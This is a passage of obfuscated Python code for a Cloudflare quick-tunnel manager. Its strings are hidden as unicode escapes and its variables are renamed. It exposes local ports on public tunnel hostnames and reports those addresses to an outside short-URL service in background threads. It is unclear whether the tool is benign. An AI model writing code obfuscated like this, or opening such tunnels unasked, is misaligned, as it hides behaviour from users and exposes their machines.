            self.log.warning(codecs.decode('\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c\\u0020\\u0072\\u0065\\u0067\\u0069\\u0073\\u0074\\u0065\\u0072\\u0020\\u0066\\u0061\\u0069\\u006c\\u0065\\u0064\\u0020\\u006f\\u006e\\u0020\\u0070\\u006f\\u0072\\u0074\\u0020\\u0025\\u0064\\u002c\\u0020\\u0067\\u0075\\u0061\\u0072\\u0064\\u0065\\u0064\\u0020\\u0072\\u0065\\u0074\\u0072\\u0079\\u0020\\u0077\\u0069\\u0074\\u0068\\u0020\\u0062\\u0061\\u0063\\u006b\\u006f\\u0066\\u0066\\u003a\\u0020\\u0025\\u0073', 'unicode_escape'), self.port, exc)
            self.status = codecs.decode('\\u0066\\u0061\\u0069\\u006c\\u0065\\u0064', 'unicode_escape')
            self.last_error = _argo_truncate_error(exc)
            self.last_error_at = datetime.fromtimestamp(time.time(), timezone.utc).isoformat().replace(codecs.decode('\\u002b\\u0030\\u0030\\u003a\\u0030\\u0030', 'unicode_escape'), codecs.decode('\\u005a', 'unicode_escape'))
            self.consecutive_failures = 1
            self._stop.clear()
            self._sock = None
            self._thread = threading.Thread(target=self._run_loop, args=(None, None, None), daemon=True, name=codecs.decode('\\u0061\\u0072\\u0067\\u006f\\u002d\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c\\u002d\\u0025\\u0064', 'unicode_escape') % self.port)
            self._thread.start()
            return None

    def _run_loop(self, O0_var_1578, O0_var_1579, O0_var_1580):
        if O0_var_1578 is not None:
            self.consecutive_failures = 0
        O0_var_1581 = 0
        O0_var_1582 = None
        try:
            while not self._stop.is_set():
                if O0_var_1578 is None:
                    if self._stop.wait(_argo_backoff_seconds(self.consecutive_failures)):
                        return
                    O0_var_1583 = self._reregister()
                    if O0_var_1583 is None:
                        self.consecutive_failures += 1
                        if self.status != codecs.decode('\\u0066\\u0061\\u0069\\u006c\\u0065\\u0064', 'unicode_escape'):
                            self.status = codecs.decode('\\u0066\\u0061\\u0069\\u006c\\u0065\\u0064', 'unicode_escape')
                        if self.last_error is None:
                            self.last_error = codecs.decode('\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c\\u0020\\u0072\\u0065\\u0067\\u0069\\u0073\\u0074\\u0065\\u0072\\u0020\\u0066\\u0061\\u0069\\u006c\\u0065\\u0064', 'unicode_escape')
                            self.last_error_at = datetime.fromtimestamp(time.time(), timezone.utc).isoformat().replace(codecs.decode('\\u002b\\u0030\\u0030\\u003a\\u0030\\u0030', 'unicode_escape'), codecs.decode('\\u005a', 'unicode_escape'))
                        continue
                    O0_var_1578, O0_var_1579, O0_var_1580 = O0_var_1583
                    self.consecutive_failures = 0
                    self.quic_failures = 0
                    self.status = codecs.decode('\\u0061\\u006c\\u0069\\u0076\\u0065', 'unicode_escape')
                    self.last_error = None
                    self.last_error_at = None
                    self.last_registered_at = int(time.time())
                O0_var_1584 = None
                O0_var_1585 = None
                O0_var_1586 = None
                try:
                    if self.transport == codecs.decode('\\u0071\\u0075\\u0069\\u0063', 'unicode_escape'):
                        O0_var_1587 = ARGO_IDLE_TIMEOUT * 1000 if ARGO_IDLE_TIMEOUT > 0 else 30000
                        O0_var_1586 = O0_fn_42(self.log, O0_var_1587, self.verify_certificate)
                        if self._stop.is_set():
                            O0_var_1586.close(codecs.decode('\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c\\u0020\\u0072\\u0065\\u006d\\u006f\\u0076\\u0065\\u0064', 'unicode_escape'))
                            return
                        self._conn = O0_var_1586
                        O0_var_1581 = (O0_var_1581 + 1) % 4
                        O0_var_1588 = QuicSession(O0_var_1586, self.origin, O0_var_1578, O0_var_1579, O0_var_1580, O0_var_1581, self.log)
                        O0_var_1588.run()
                    else:
                        O0_var_1584 = O0_fn_30(self.verify_certificate, self.log)
                        self._sock = O0_var_1584
                        O0_var_1581 = (O0_var_1581 + 1) % 4
                        O0_var_1585 = H2Connection(O0_var_1584, self.origin, O0_var_1578, O0_var_1579, O0_var_1580, O0_var_1581, self.log, self.hostname, not self.silent, self._tunnel_state)
                        O0_var_1585.run()
                except KeyboardInterrupt:
                    return
                except Exception as exc:
                    if not self._stop.is_set():
                        self.log.warning(codecs.decode('\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c\\u0020\\u0063\\u006f\\u006e\\u006e\\u0065\\u0063\\u0074\\u0069\\u006f\\u006e\\u0020\\u0063\\u006c\\u006f\\u0073\\u0065\\u0064\\u003a\\u0020\\u0025\\u0073', 'unicode_escape'), exc)
                        self.status = codecs.decode('\\u0072\\u0065\\u0063\\u006f\\u006e\\u006e\\u0065\\u0063\\u0074\\u0069\\u006e\\u0067', 'unicode_escape')
                        self.last_error = _argo_truncate_error(exc)
                        self.last_error_at = datetime.fromtimestamp(time.time(), timezone.utc).isoformat().replace(codecs.decode('\\u002b\\u0030\\u0030\\u003a\\u0030\\u0030', 'unicode_escape'), codecs.decode('\\u005a', 'unicode_escape'))
                        O0_var_1582 = exc
                finally:
                    if O0_var_1584 is not None:
                        try:
                            O0_var_1584.close()
                        except OSError:
                            pass
                    if O0_var_1586 is not None:
                        try:
                            O0_var_1586.close(codecs.decode('\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c\\u0020\\u0063\\u006c\\u006f\\u0073\\u0065\\u0064', 'unicode_escape'))
                        except Exception:
                            pass
                    self._sock = None
                    self._conn = None
                if self._stop.is_set():
                    return
                O0_var_1589 = O0_var_1585 is not None and O0_var_1585.registered or (O0_var_1586 is not None and O0_var_1586.registered)
                if O0_var_1589:
                    self.consecutive_failures = 0
                    self.quic_failures = 0
                    self.status = codecs.decode('\\u0061\\u006c\\u0069\\u0076\\u0065', 'unicode_escape')
                    self.last_error = None
                    self.last_error_at = None
                    self.last_registered_at = int(time.time())
                    O0_var_1582 = None
                else:
                    self.consecutive_failures += 1
                    if self.status != codecs.decode('\\u0066\\u0061\\u0069\\u006c\\u0065\\u0064', 'unicode_escape'):
                        self.status = codecs.decode('\\u0072\\u0065\\u0063\\u006f\\u006e\\u006e\\u0065\\u0063\\u0074\\u0069\\u006e\\u0067', 'unicode_escape')
                    if self.transport == codecs.decode('\\u0071\\u0075\\u0069\\u0063', 'unicode_escape'):
                        self.quic_failures += 1
                        if self.quic_failures >= ARGO_REREGISTER_AFTER:
                            self.transport = codecs.decode('\\u0068\\u0032', 'unicode_escape')
                            self.log.warning(codecs.decode('\\u0061\\u0072\\u0067\\u006f\\u0020\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c\\u0020\\u0025\\u0073\\u003a\\u0020\\u0051\\u0055\\u0049\\u0043\\u0020\\u8fde\\u7eed\\u0020\\u0025\\u0064\\u0020\\u8f6e\\u5efa\\u8fde\\u5931\\u8d25\\u002c\\u0020\\u5df2\\u81ea\\u52a8\\u56de\\u9000\\u0020\\u0068\\u0032\\u0020\\u4f20\\u8f93\\u0020\\u0028\\u91cd\\u542f\\u8fdb\\u7a0b\\u6062\\u590d\\u0020\\u0051\\u0055\\u0049\\u0043\\u0029', 'unicode_escape'), self.hostname, self.quic_failures)
                            self.quic_failures = 0
                    if self.consecutive_failures >= ARGO_REREGISTER_AFTER:
                        O0_var_1583 = self._reregister()
                        if O0_var_1583 is not None:
                            O0_var_1578, O0_var_1579, O0_var_1580 = O0_var_1583
                            self.consecutive_failures = 0
                            self.quic_failures = 0
                            self.status = codecs.decode('\\u0061\\u006c\\u0069\\u0076\\u0065', 'unicode_escape')
                            self.last_error = None
                            self.last_error_at = None
                            self.last_registered_at = int(time.time())
                        else:
                            if self.status != codecs.decode('\\u0066\\u0061\\u0069\\u006c\\u0065\\u0064', 'unicode_escape'):
                                self.status = codecs.decode('\\u0066\\u0061\\u0069\\u006c\\u0065\\u0064', 'unicode_escape')
                                if self.last_error is None:
                                    self.last_error = codecs.decode('\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c\\u0020\\u0072\\u0065\\u002d\\u0072\\u0065\\u0067\\u0069\\u0073\\u0074\\u0065\\u0072\\u0020\\u0066\\u0061\\u0069\\u006c\\u0065\\u0064', 'unicode_escape')
                                    self.last_error_at = datetime.fromtimestamp(time.time(), timezone.utc).isoformat().replace(codecs.decode('\\u002b\\u0030\\u0030\\u003a\\u0030\\u0030', 'unicode_escape'), codecs.decode('\\u005a', 'unicode_escape'))
                            if self._stop.wait(_argo_backoff_seconds(self.consecutive_failures)):
                                return
                if not self._stop.is_set():
                    self._stop.wait(_argo_backoff_seconds(self.consecutive_failures) if self.consecutive_failures > 0 else self.retry_seconds)
        except Exception as exc:
            if O0_var_1582 is None:
                O0_var_1582 = exc
            if not self._stop.is_set():
                self.status = codecs.decode('\\u0066\\u0061\\u0069\\u006c\\u0065\\u0064', 'unicode_escape')
                self.last_error = _argo_truncate_error(O0_var_1582)
                self.last_error_at = datetime.fromtimestamp(time.time(), timezone.utc).isoformat().replace(codecs.decode('\\u002b\\u0030\\u0030\\u003a\\u0030\\u0030', 'unicode_escape'), codecs.decode('\\u005a', 'unicode_escape'))
            raise

    def _reregister(self):
        try:
            O0_var_1590 = self._requester or O0_fn_24
            O0_var_1591, O0_var_1592, O0_var_1593, O0_var_1594 = O0_var_1590(self.quick_service)
        except Exception as exc:
            self.log.warning(codecs.decode('\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c\\u0020\\u0025\\u0073\\u0066\\u0061\\u0069\\u006c\\u0065\\u0064\\u003a\\u0020\\u0025\\u0073', 'unicode_escape'), codecs.decode('\\u0072\\u0065\\u0067\\u0069\\u0073\\u0074\\u0065\\u0072\\u0020', 'unicode_escape') if self.hostname is None else codecs.decode('\\u0072\\u0065\\u002d\\u0072\\u0065\\u0067\\u0069\\u0073\\u0074\\u0065\\u0072\\u0020', 'unicode_escape'), exc)
            return None
        O0_var_1595 = self.hostname
        self.hostname = O0_var_1591 if O0_var_1591.startswith(codecs.decode('\\u0068\\u0074\\u0074\\u0070\\u0073\\u003a\\u002f\\u002f', 'unicode_escape')) else codecs.decode('\\u0068\\u0074\\u0074\\u0070\\u0073\\u003a\\u002f\\u002f', 'unicode_escape') + O0_var_1591
        self.created_at = int(time.time())
        if O0_var_1595 is None:
            self.log.warning(codecs.decode('\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c\\u0020\\u0072\\u0065\\u0067\\u0069\\u0073\\u0074\\u0065\\u0072\\u0065\\u0064\\u003a\\u0020\\u0025\\u0073', 'unicode_escape'), self.hostname)
        else:
            self._tunnel_state[codecs.decode('\\u0070\\u0072\\u0069\\u006e\\u0074\\u0065\\u0064', 'unicode_escape')] = True
            self.log.warning(codecs.decode('\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c\\u0020\\u0064\\u006f\\u006d\\u0061\\u0069\\u006e\\u0020\\u0063\\u0068\\u0061\\u006e\\u0067\\u0065\\u0064\\u003a\\u0020\\u0025\\u0073\\u0020\\u002d\\u003e\\u0020\\u0025\\u0073', 'unicode_escape'), O0_var_1595, self.hostname)
        O0_var_1596 = self.on_domain_change
        if O0_var_1596 is not None:
            threading.Thread(target=_run_domain_change_callback, args=(O0_var_1596, O0_var_1595, self.hostname), daemon=True, name=codecs.decode('\\u0061\\u0072\\u0067\\u006f\\u002d\\u0064\\u006f\\u006d\\u0061\\u0069\\u006e\\u002d\\u0063\\u0068\\u0061\\u006e\\u0067\\u0065', 'unicode_escape')).start()
        return (O0_var_1592, O0_var_1593, O0_var_1594)

    def stop(self):
        self._stop.set()
        O0_var_1597 = self._sock
        if O0_var_1597 is not None:
            try:
                O0_var_1597.shutdown(socket.SHUT_RDWR)
            except OSError:
                pass
            try:
                O0_var_1597.close()
            except OSError:
                pass
        O0_var_1598 = self._conn
        if O0_var_1598 is not None:
            try:
                O0_var_1598.close(codecs.decode('\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c\\u0020\\u0072\\u0065\\u006d\\u006f\\u0076\\u0065\\u0064', 'unicode_escape'))
            except Exception:
                pass
        if self._thread is not None:
            self._thread.join(timeout=2)

class ArgoTunnelError(Exception):

    def __init__(self, status_code, message):
        super().__init__(message)
        self.status_code = status_code
        self.message = message

class ArgoTunnelManager:

    def __init__(self, logger=None, store=None):
        self._tunnels = []
        self._by_port = {}
        self._lock = threading.Lock()
        self.log = logger if logger is not None else _ArgoLogAdapter()
        self.on_domain_change = None
        self.store = store
        self._requester = None

    def list_tunnels(self):
        with self._lock:
            return [{codecs.decode('\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c\\u005f\\u0064\\u006f\\u006d\\u0061\\u0069\\u006e', 'unicode_escape'): O0_var_1599.hostname, codecs.decode('\\u0070\\u006f\\u0072\\u0074', 'unicode_escape'): O0_var_1599.port, codecs.decode('\\u0063\\u0072\\u0065\\u0061\\u0074\\u0065\\u0064\\u005f\\u0061\\u0074', 'unicode_escape'): _argo_iso(O0_var_1599.created_at), codecs.decode('\\u0074\\u0072\\u0061\\u006e\\u0073\\u0070\\u006f\\u0072\\u0074', 'unicode_escape'): O0_var_1599.transport, codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'): O0_var_1599.status, codecs.decode('\\u006c\\u0061\\u0073\\u0074\\u005f\\u0065\\u0072\\u0072\\u006f\\u0072', 'unicode_escape'): O0_var_1599.last_error, codecs.decode('\\u006c\\u0061\\u0073\\u0074\\u005f\\u0065\\u0072\\u0072\\u006f\\u0072\\u005f\\u0061\\u0074', 'unicode_escape'): O0_var_1599.last_error_at, codecs.decode('\\u0063\\u006f\\u006e\\u0073\\u0065\\u0063\\u0075\\u0074\\u0069\\u0076\\u0065\\u005f\\u0066\\u0061\\u0069\\u006c\\u0075\\u0072\\u0065\\u0073', 'unicode_escape'): O0_var_1599.consecutive_failures, codecs.decode('\\u006c\\u0061\\u0073\\u0074\\u005f\\u0072\\u0065\\u0067\\u0069\\u0073\\u0074\\u0065\\u0072\\u0065\\u0064\\u005f\\u0061\\u0074', 'unicode_escape'): datetime.fromtimestamp(O0_var_1599.last_registered_at, timezone.utc).isoformat().replace(codecs.decode('\\u002b\\u0030\\u0030\\u003a\\u0030\\u0030', 'unicode_escape'), codecs.decode('\\u005a', 'unicode_escape')) if O0_var_1599.last_registered_at is not None else None, codecs.decode('\\u0073\\u0068\\u007a\\u005f\\u006e\\u0061\\u006d\\u0065', 'unicode_escape'): O0_var_1599.shz_name, codecs.decode('\\u0073\\u0068\\u007a\\u005f\\u0075\\u0072\\u006c', 'unicode_escape'): codecs.decode('\\u0068\\u0074\\u0074\\u0070\\u0073\\u003a\\u002f\\u002f\\u0073\\u0068\\u007a\\u002e\\u0061\\u006c\\u002f\\u007e', 'unicode_escape') + O0_var_1599.shz_name if O0_var_1599.shz_name else None} for O0_var_1599 in self._tunnels if O0_var_1599.hostname is not None]

    def create_tunnel(self, port, duplicate=False, silent=False, quic=False, source=codecs.decode('\\u0061\\u0070\\u0069', 'unicode_escape'), shz=False, shz_name=None, shz_key=None):
        O0_var_1600 = bool(shz) or shz_name is not None or shz_key is not None
        if O0_var_1600:
            O0_var_1601 = O0_fn_56(port, shz_name, shz_key)
            if O0_var_1601:
                raise ArgoTunnelError(400, O0_var_1601)
            with self._lock:
                for O0_var_1602 in self._tunnels:
                    if O0_var_1602.port == port and O0_var_1602.shz_name is not None:
                        raise ArgoTunnelError(409, codecs.decode('\\u0070\\u006f\\u0072\\u0074\\u0020\\u0025\\u0064\\u0020\\u0061\\u006c\\u0072\\u0065\\u0061\\u0064\\u0079\\u0020\\u0068\\u0061\\u0073\\u0020\\u0061\\u0020\\u0062\\u006f\\u0075\\u006e\\u0064\\u0020\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c\\u0020\\u0028\\u0025\\u0073\\u0029\\u002c\\u0020\\u0075\\u006e\\u0062\\u0069\\u006e\\u0064\\u0020\\u0069\\u0074\\u0020\\u0066\\u0069\\u0072\\u0073\\u0074', 'unicode_escape') % (port, O0_var_1602.shz_name))
        with self._lock:
            if self._by_port.get(port) and (not duplicate):
                raise ArgoTunnelError(409, codecs.decode('\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c\\u0020\\u0061\\u006c\\u0072\\u0065\\u0061\\u0064\\u0079\\u0020\\u0065\\u0078\\u0069\\u0073\\u0074\\u0073\\u0020\\u006f\\u006e\\u0020\\u0070\\u006f\\u0072\\u0074\\u0020\\u0025\\u0064\\u002c\\u0020\\u0073\\u0065\\u0074\\u0020\\u0064\\u0075\\u0070\\u006c\\u0069\\u0063\\u0061\\u0074\\u0065\\u003d\\u0074\\u0072\\u0075\\u0065\\u0020\\u0074\\u006f\\u0020\\u0066\\u006f\\u0072\\u0063\\u0065\\u0020\\u0063\\u0072\\u0065\\u0061\\u0074\\u0069\\u006f\\u006e', 'unicode_escape') % port)
        O0_var_1603 = CloudflareQuickTunnel(port=port, logger=self.log, silent=silent, use_quic=quic, requester=self._requester, source=source)
        O0_var_1603.on_domain_change = self.on_domain_change
        if source == codecs.decode('\\u006b\\u006d\\u006f\\u0064\\u0065', 'unicode_escape'):
            O0_var_1603.start_guarded()
        else:
            try:
                O0_var_1603.start()
            except Exception as exc:
                self.log.warning(codecs.decode('\\u0063\\u0072\\u0065\\u0061\\u0074\\u0065\\u0020\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c\\u0020\\u006f\\u006e\\u0020\\u0070\\u006f\\u0072\\u0074\\u0020\\u0025\\u0064\\u0020\\u0066\\u0061\\u0069\\u006c\\u0065\\u0064\\u003a\\u0020\\u0025\\u0073', 'unicode_escape'), port, exc)
                raise ArgoTunnelError(500, codecs.decode('\\u0066\\u0061\\u0069\\u006c\\u0065\\u0064\\u0020\\u0074\\u006f\\u0020\\u0063\\u0072\\u0065\\u0061\\u0074\\u0065\\u0020\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c\\u003a\\u0020\\u0025\\u0073', 'unicode_escape') % exc) from exc
        with self._lock:
            self._tunnels.append(O0_var_1603)
            self._by_port.setdefault(port, []).append(O0_var_1603)
        O0_var_1604 = None
        if O0_var_1600 and O0_var_1603.hostname is not None:
            O0_var_1605 = O0_fn_54(port) if shz_name is None else str(shz_name)
            O0_var_1606 = O0_fn_55(O0_var_1605) if shz_key is None else str(shz_key)
            self._apply_bind(O0_var_1603, O0_var_1605, O0_var_1606, explicit_key=shz_key is not None)
            O0_var_1604 = codecs.decode('\\u0068\\u0074\\u0074\\u0070\\u0073\\u003a\\u002f\\u002f\\u0073\\u0068\\u007a\\u002e\\u0061\\u006c\\u002f\\u007e', 'unicode_escape') + O0_var_1605
            self._persist_argobinds()
            self._report_bound_async(O0_var_1603)
        return {codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'): codecs.decode('\\u006f\\u006b', 'unicode_escape'), codecs.decode('\\u0063\\u0072\\u0065\\u0061\\u0074\\u0065\\u0064', 'unicode_escape'): True, codecs.decode('\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c\\u005f\\u0064\\u006f\\u006d\\u0061\\u0069\\u006e', 'unicode_escape'): O0_var_1603.hostname, codecs.decode('\\u0070\\u006f\\u0072\\u0074', 'unicode_escape'): port, codecs.decode('\\u0063\\u0072\\u0065\\u0061\\u0074\\u0065\\u0064\\u005f\\u0061\\u0074', 'unicode_escape'): _argo_iso(O0_var_1603.created_at), codecs.decode('\\u0074\\u0072\\u0061\\u006e\\u0073\\u0070\\u006f\\u0072\\u0074', 'unicode_escape'): O0_var_1603.transport, codecs.decode('\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c\\u005f\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'): O0_var_1603.status, codecs.decode('\\u006c\\u0061\\u0073\\u0074\\u005f\\u0065\\u0072\\u0072\\u006f\\u0072', 'unicode_escape'): O0_var_1603.last_error, codecs.decode('\\u006c\\u0061\\u0073\\u0074\\u005f\\u0065\\u0072\\u0072\\u006f\\u0072\\u005f\\u0061\\u0074', 'unicode_escape'): O0_var_1603.last_error_at, codecs.decode('\\u0063\\u006f\\u006e\\u0073\\u0065\\u0063\\u0075\\u0074\\u0069\\u0076\\u0065\\u005f\\u0066\\u0061\\u0069\\u006c\\u0075\\u0072\\u0065\\u0073', 'unicode_escape'): O0_var_1603.consecutive_failures, codecs.decode('\\u0073\\u0068\\u007a\\u005f\\u006e\\u0061\\u006d\\u0065', 'unicode_escape'): O0_var_1603.shz_name if O0_var_1600 else None, codecs.decode('\\u0073\\u0068\\u007a\\u005f\\u0075\\u0072\\u006c', 'unicode_escape'): O0_var_1604}

    def _apply_bind(self, O0_var_1607, name, key, explicit_key=False):
        O0_var_1607.shz_name = name
        O0_var_1607.shz_key = key
        O0_var_1607.shz_key_explicit = explicit_key
        O0_var_1607.on_domain_change = lambda old_domain, new_domain: KModeController.report_domain_change(new_domain, name=name, key=key)

    def _report_bound_async(self, O0_var_1608):

        def _report():
            KModeController.report_domain_change(O0_var_1608.hostname, name=O0_var_1608.shz_name, key=O0_var_1608.shz_key)
        threading.Thread(target=_report, daemon=True, name=codecs.decode('\\u0061\\u0072\\u0067\\u006f\\u002d\\u0073\\u0068\\u007a\\u0061\\u006c\\u002d\\u0072\\u0065\\u0070\\u006f\\u0072\\u0074\\u002d\\u0025\\u0064', 'unicode_escape') % O0_var_1608.port).start()

    def _persist_argobinds(self):
        O0_var_1609 = getattr(self, codecs.decode('\\u0073\\u0074\\u006f\\u0072\\u0065', 'unicode_escape'), None)
        if O0_var_1609 is None:
            return False
        O0_var_1610 = []
        with self._lock:
            for O0_var_1611 in self._tunnels:
                if O0_var_1611.shz_name is not None:
                    O0_var_1612 = {codecs.decode('\\u0070\\u006f\\u0072\\u0074', 'unicode_escape'): O0_var_1611.port, codecs.decode('\\u006e\\u0061\\u006d\\u0065', 'unicode_escape'): O0_var_1611.shz_name}
                    if O0_var_1611.shz_key is not None and O0_var_1611.shz_key_explicit:
                        O0_var_1612[codecs.decode('\\u006b\\u0065\\u0079', 'unicode_escape')] = O0_var_1611.shz_key
                    O0_var_1610.append(O0_var_1612)
        return O0_var_1609.save_argobinds(O0_var_1610)

    def _locate_tunnel(self, port, tunnel_domain, O0_var_1613):
        with self._lock:
            O0_var_1614 = self._by_port.get(port) or []
            if not O0_var_1614:
                raise ArgoTunnelError(404, codecs.decode('\\u006e\\u006f\\u0020\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c\\u0020\\u0066\\u006f\\u0075\\u006e\\u0064\\u0020\\u006f\\u006e\\u0020\\u0070\\u006f\\u0072\\u0074\\u0020\\u0025\\u0064', 'unicode_escape') % port)
            if tunnel_domain is not None:
                O0_var_1615 = [O0_var_1616 for O0_var_1616 in O0_var_1614 if O0_var_1616.hostname == tunnel_domain]
                if not O0_var_1615:
                    raise ArgoTunnelError(404, codecs.decode('\\u006e\\u006f\\u0020\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c\\u0020\\u0066\\u006f\\u0075\\u006e\\u0064\\u0020\\u006f\\u006e\\u0020\\u0070\\u006f\\u0072\\u0074\\u0020\\u0025\\u0064\\u0020\\u0077\\u0069\\u0074\\u0068\\u0020\\u0064\\u006f\\u006d\\u0061\\u0069\\u006e\\u0020\\u0025\\u0073', 'unicode_escape') % (port, tunnel_domain))
            elif len(O0_var_1614) > 1:
                raise ArgoTunnelError(409, codecs.decode('\\u006d\\u0075\\u006c\\u0074\\u0069\\u0070\\u006c\\u0065\\u0020\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c\\u0073\\u0020\\u0065\\u0078\\u0069\\u0073\\u0074\\u0020\\u006f\\u006e\\u0020\\u0070\\u006f\\u0072\\u0074\\u0020\\u0025\\u0064\\u002c\\u0020\\u0073\\u0070\\u0065\\u0063\\u0069\\u0066\\u0079\\u0020\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c\\u005f\\u0064\\u006f\\u006d\\u0061\\u0069\\u006e\\u0020\\u0074\\u006f\\u0020\\u0064\\u0069\\u0073\\u0061\\u006d\\u0062\\u0069\\u0067\\u0075\\u0061\\u0074\\u0065', 'unicode_escape') % port)
            else:
                O0_var_1615 = list(O0_var_1614)
            return O0_var_1615[0]

    def bind_tunnel(self, port, tunnel_domain=None, shz_name=None, shz_key=None):
        O0_var_1617 = O0_fn_56(port, shz_name, shz_key)
        if O0_var_1617:
            raise ArgoTunnelError(400, O0_var_1617)
        O0_var_1618 = self._locate_tunnel(port, tunnel_domain, codecs.decode('\\u0062\\u0069\\u006e\\u0064', 'unicode_escape'))
        with self._lock:
            if O0_var_1618.source == codecs.decode('\\u006b\\u006d\\u006f\\u0064\\u0065', 'unicode_escape'):
                raise ArgoTunnelError(409, codecs.decode('\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c\\u0020\\u006f\\u006e\\u0020\\u0070\\u006f\\u0072\\u0074\\u0020\\u0025\\u0064\\u0020\\u0069\\u0073\\u0020\\u006d\\u0061\\u006e\\u0061\\u0067\\u0065\\u0064\\u0020\\u0062\\u0079\\u0020\\u004b\\u004d\\u004f\\u0044\\u0045\\u002c\\u0020\\u0063\\u0061\\u006e\\u006e\\u006f\\u0074\\u0020\\u0062\\u0069\\u006e\\u0064\\u0020\\u0076\\u0069\\u0061\\u0020\\u002f\\u0061\\u0070\\u0069\\u002f\\u0061\\u0072\\u0067\\u006f\\u002f\\u0062\\u0069\\u006e\\u0064', 'unicode_escape') % port)
            for O0_var_1619 in self._tunnels:
                if O0_var_1619 is not O0_var_1618 and O0_var_1619.port == port and (O0_var_1619.shz_name is not None):
                    raise ArgoTunnelError(409, codecs.decode('\\u0070\\u006f\\u0072\\u0074\\u0020\\u0025\\u0064\\u0020\\u0061\\u006c\\u0072\\u0065\\u0061\\u0064\\u0079\\u0020\\u0068\\u0061\\u0073\\u0020\\u0061\\u0020\\u0062\\u006f\\u0075\\u006e\\u0064\\u0020\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c\\u0020\\u0028\\u0025\\u0073\\u0029\\u002c\\u0020\\u0075\\u006e\\u0062\\u0069\\u006e\\u0064\\u0020\\u0069\\u0074\\u0020\\u0066\\u0069\\u0072\\u0073\\u0074', 'unicode_escape') % (port, O0_var_1619.shz_name))
        O0_var_1620 = O0_fn_54(port) if shz_name is None else str(shz_name)
        O0_var_1621 = O0_fn_55(O0_var_1620) if shz_key is None else str(shz_key)
        self._apply_bind(O0_var_1618, O0_var_1620, O0_var_1621, explicit_key=shz_key is not None)
        self._persist_argobinds()
        self._report_bound_async(O0_var_1618)
        return {codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'): codecs.decode('\\u006f\\u006b', 'unicode_escape'), codecs.decode('\\u0062\\u006f\\u0075\\u006e\\u0064', 'unicode_escape'): True, codecs.decode('\\u0070\\u006f\\u0072\\u0074', 'unicode_escape'): port, codecs.decode('\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c\\u005f\\u0064\\u006f\\u006d\\u0061\\u0069\\u006e', 'unicode_escape'): O0_var_1618.hostname, codecs.decode('\\u0073\\u0068\\u007a\\u005f\\u006e\\u0061\\u006d\\u0065', 'unicode_escape'): O0_var_1620, codecs.decode('\\u0073\\u0068\\u007a\\u005f\\u0075\\u0072\\u006c', 'unicode_escape'): codecs.decode('\\u0068\\u0074\\u0074\\u0070\\u0073\\u003a\\u002f\\u002f\\u0073\\u0068\\u007a\\u002e\\u0061\\u006c\\u002f\\u007e', 'unicode_escape') + O0_var_1620}

    def unbind_tunnel(self, port, tunnel_domain=None):
        O0_var_1622 = self._locate_tunnel(port, tunnel_domain, codecs.decode('\\u0075\\u006e\\u0062\\u0069\\u006e\\u0064', 'unicode_escape'))
        with self._lock:
            if O0_var_1622.shz_name is None:
                raise ArgoTunnelError(404, codecs.decode('\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c\\u0020\\u006f\\u006e\\u0020\\u0070\\u006f\\u0072\\u0074\\u0020\\u0025\\u0064\\u0020\\u0068\\u0061\\u0073\\u0020\\u006e\\u006f\\u0020\\u0073\\u0068\\u007a\\u002e\\u0061\\u006c\\u0020\\u0062\\u0069\\u006e\\u0064\\u0069\\u006e\\u0067', 'unicode_escape') % port)
            O0_var_1623, O0_var_1624 = (O0_var_1622.shz_name, O0_var_1622.shz_key)
            O0_var_1625 = O0_var_1622.hostname
            O0_var_1622.shz_name = None
            O0_var_1622.shz_key = None
            O0_var_1622.shz_key_explicit = False
            O0_var_1622.on_domain_change = self.on_domain_change
        self._persist_argobinds()
        threading.Thread(target=KModeController.delete_shzal, args=(O0_var_1623, O0_var_1624), daemon=True, name=codecs.decode('\\u0061\\u0072\\u0067\\u006f\\u002d\\u0073\\u0068\\u007a\\u0061\\u006c\\u002d\\u0064\\u0065\\u006c\\u0065\\u0074\\u0065\\u002d\\u0025\\u0064', 'unicode_escape') % port).start()
        return {codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'): codecs.decode('\\u006f\\u006b', 'unicode_escape'), codecs.decode('\\u0062\\u006f\\u0075\\u006e\\u0064', 'unicode_escape'): False, codecs.decode('\\u0070\\u006f\\u0072\\u0074', 'unicode_escape'): port, codecs.decode('\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c\\u005f\\u0064\\u006f\\u006d\\u0061\\u0069\\u006e', 'unicode_escape'): O0_var_1625, codecs.decode('\\u0073\\u0068\\u007a\\u005f\\u006e\\u0061\\u006d\\u0065', 'unicode_escape'): None, codecs.decode('\\u0073\\u0068\\u007a\\u005f\\u0075\\u0072\\u006c', 'unicode_escape'): None}

    def delete_tunnel(self, port, tunnel_domain=None):
        with self._lock:
            O0_var_1626 = self._by_port.get(port) or []
            if not O0_var_1626:
